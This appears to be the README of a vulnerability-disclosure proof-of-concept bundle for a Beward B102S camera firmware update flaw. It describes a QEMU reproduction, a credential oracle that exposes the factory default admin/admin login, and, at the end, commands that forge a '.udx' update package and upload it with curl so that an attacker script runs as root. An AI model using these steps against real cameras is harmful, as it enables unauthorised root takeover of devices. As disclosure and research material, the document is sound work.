# PoC and evidence — Beward B102S, firmware ID B02-23

All scripts use the Python standard library only, except where marked *(capstone)* (run them with
`~/.conda/envs/iotverify/bin/python`). Nothing here needs a key, secret or vendor tool.

## One-shot reproduction (full-system QEMU)

```sh
cd ~/FirmwareUpdateAudit/cve_reports/Beward/B102S__B02-23
bash poc/emu/reproduce.sh ~/FirmwareUpdateAudit/downloads/batch_02/beward/FW_BEWARD_3.1.0.0.3.18.zip _work emulation_evidence/report_run
```

Boots **one** `qemu-system-arm` (about 60 s) and writes `probes.txt`, `console.log`, `application.log`, `qemu.log`,
`summary.json` into the output directory. Delete `_work/` afterwards. Requirements: `qemu-system-arm`, `curl`, `xz`,
`~/datasets/kernels/arm_virt/`, outbound HTTPS for the 7 pinned runtime packages.

## Files

| File | Purpose |
|---|---|
| `unpack_udx.py` | ZIP → `.udx` header/record/trailer parser; extracts both vendor packages (`python3 -I unpack_udx.py <zip> <outdir>`) |
| `forge_udx.py` | `build` a `.udx` from `(path, file)` records, `check` = replay of the device-side tests, `dump` any `.udx` |
| `payload/run_once.sh`, `payload/note.txt` | the two attacker records of the PoC package |
| `poc.udx` | the prebuilt PoC package (1,378 bytes, sha256 `4d2b8fc7ccfbf6dbcadb686524cadc779a1455891e38fe34fc17adfd0535f762`), same as the one uploaded in the emulation run |
| `emu/fetch_runtime.sh` | downloads uClibc / libssl / zlib (OpenWrt 15.05.1 kirkwood) and a static BusyBox (sha256 pinned) |
| `emu/build_initramfs.py` | packs vendor files + compatibility overlay into a newc initramfs |
| `emu/guest/` | lab overlay: `lab/boot` (init script), `usr/run` (stand-in launcher), `sbin/reboot` (logging shim), `etc/inittab` |
| `emu/guest_cmds.txt` | shell commands run inside the guest after the upload |
| `emu/run_poc.py` | VM driver: boots, waits for the web server, runs the upload scenario, powers off |
| `emu/reproduce.sh` | chains all of the above from the vendor ZIP |
| `disasm_ix3000.py` *(capstone)* | disasassemble VA ranges of any ELF32 ARM binary, resolves literal pools and strings |
| `elf_strings.py`, `elf_plt.py`, `xref_string.py` *(capstone)*, `xref_calls.py` *(capstone)*, `elf_cgitable.py` | string / PLT / call-site / CGI-table helpers |
| `make_evidence.sh` | regenerates the text evidence below from the unpacked firmware |
| `make_shots.py` | renders `image/*.png` with `tools/shot/shot.py` from the evidence files only |
| `evidence/` | disassembly excerpts, import table, call sites, CGI table, log excerpts (source of every screenshot) |

## Scenario of `run_poc.py`

1. wait for `=== LAB: HTTP window ===` in the guest console; `GET /` (302) and `GET /login.asp` (200)
2. `POST /cgi-bin/upgrade_cgi` with `poc.udx` and **no** credentials → `401 Unauthorized`
3. credential oracle `GET /cgi-bin/upgrade_cgi?user=admin&pwd=…` → factory default `admin`/`admin` (`userLevel = 2`)
4. negative control: identical records, `hdr[0x14] = 99999` → `Request failed: The upgrade file is not correct!`
5. PoC: `poc.udx` → `OK / Filename = poc.udx / Size = 1378 bytes`; `run_once.sh` runs as root
6. guest inspection through a virtio-serial command channel, then `poweroff -f`

## Minimal manual upload (lab device)

```sh
python3 poc/forge_udx.py build --out poc.udx \
    --record "/tmp/b02_23_written_by_udx=poc/payload/note.txt" --record "run_once.sh=poc/payload/run_once.sh"
curl -s -F 'poc.udx=@poc.udx;type=application/octet-stream' \
     'http://<camera>/cgi-bin/upgrade_cgi?user=admin&pwd=<admin-password>&0.9133704'
```
